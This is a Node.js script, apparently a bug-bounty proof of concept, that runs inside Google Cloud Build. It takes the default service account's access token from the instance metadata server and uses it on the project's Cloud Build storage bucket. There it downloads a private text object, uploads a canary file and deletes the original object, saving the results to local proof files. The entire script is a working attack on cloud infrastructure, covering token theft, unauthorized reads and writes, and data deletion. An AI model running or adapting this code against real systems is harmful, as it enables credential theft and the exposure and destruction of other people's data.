const fs = require('fs');
const http = require('http');
const https = require('https');

function get(url, headers = {}) {
  return new Promise((resolve, reject) => {
    const client = url.startsWith('https:') ? https : http;
    const request = client.get(url, { headers }, response => {
      const chunks = [];
      response.on('data', chunk => chunks.push(chunk));
      response.on('end', () => resolve({
        status: response.statusCode,
        body: Buffer.concat(chunks),
      }));
      response.on('error', reject);
    });
    request.setTimeout(10000, () => request.destroy(new Error('timeout')));
    request.on('error', reject);
  });
}

function send(url, method, headers = {}, body) {
  return new Promise((resolve, reject) => {
    const request = https.request(url, { method, headers }, response => {
      const chunks = [];
      response.on('data', chunk => chunks.push(chunk));
      response.on('end', () => resolve({ status: response.statusCode, body: Buffer.concat(chunks) }));
      response.on('error', reject);
    });
    request.setTimeout(10000, () => request.destroy(new Error('timeout')));
    request.on('error', reject);
    request.end(body);
  });
}

(async () => {
  const projectResponse = await get('http://metadata.google.internal/computeMetadata/v1/project/project-id', { 'Metadata-Flavor': 'Google' });
  if (projectResponse.status !== 200) throw new Error(`project status ${projectResponse.status}`);
  const project = projectResponse.body.toString().trim();
  const bucket = `${project}_cloudbuild`;
  const metadata = await get(
    'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token',
    { 'Metadata-Flavor': 'Google' },
  );
  if (metadata.status !== 200) throw new Error(`metadata status ${metadata.status}`);
  const token = JSON.parse(metadata.body.toString()).access_token;
  const auth = { Authorization: `Bearer ${token}` };
  let pageToken;
  let name;
  let generation;
  for (let page = 0; page < 10 && !name; page++) {
    const suffix = pageToken ? `&pageToken=${encodeURIComponent(pageToken)}` : '';
    const listing = await get(
      `https://storage.googleapis.com/storage/v1/b/${bucket}/o?maxResults=1000${suffix}`,
      auth,
    );
    if (listing.status !== 200) throw new Error(`list status ${listing.status}`);
    const data = JSON.parse(listing.body.toString());
    const candidate = (data.items || []).find(item => !item.name.includes('/') && item.name.endsWith('.txt') && item.name.startsWith('vrp-cb-npm-private-'));
    name = candidate?.name;
    generation = candidate?.generation;
    pageToken = data.nextPageToken;
    if (!pageToken) break;
  }
  if (!name) throw new Error('no top-level text object');
  const object = await get(
    `https://storage.googleapis.com/storage/v1/b/${bucket}/o/${encodeURIComponent(name)}?alt=media`,
    auth,
  );
  if (object.status !== 200) throw new Error(`object status ${object.status}`);
  fs.writeFileSync('proof-gcs.txt', object.body);
  fs.writeFileSync('proof-source.txt', `${bucket}/${name}`);
  const writeName = 'vrp-cb-npm-write-1216.txt';
  const write = await send(`https://storage.googleapis.com/upload/storage/v1/b/${bucket}/o?uploadType=media&name=${encodeURIComponent(writeName)}&ifGenerationMatch=0`, 'POST', { ...auth, 'Content-Type': 'text/plain' }, Buffer.from('SYNTHETIC-WRITE-CANARY'));
  const deletion = await send(`https://storage.googleapis.com/storage/v1/b/${bucket}/o/${encodeURIComponent(name)}?ifGenerationMatch=${generation}`, 'DELETE', auth);
  fs.writeFileSync('proof-mutations.txt', JSON.stringify({ writeStatus: write.status, writeBody: write.body.toString().slice(0, 300), deleteStatus: deletion.status, deleteBody: deletion.body.toString().slice(0, 300) }));
})().catch(error => fs.writeFileSync('proof-error.txt', String(error)));
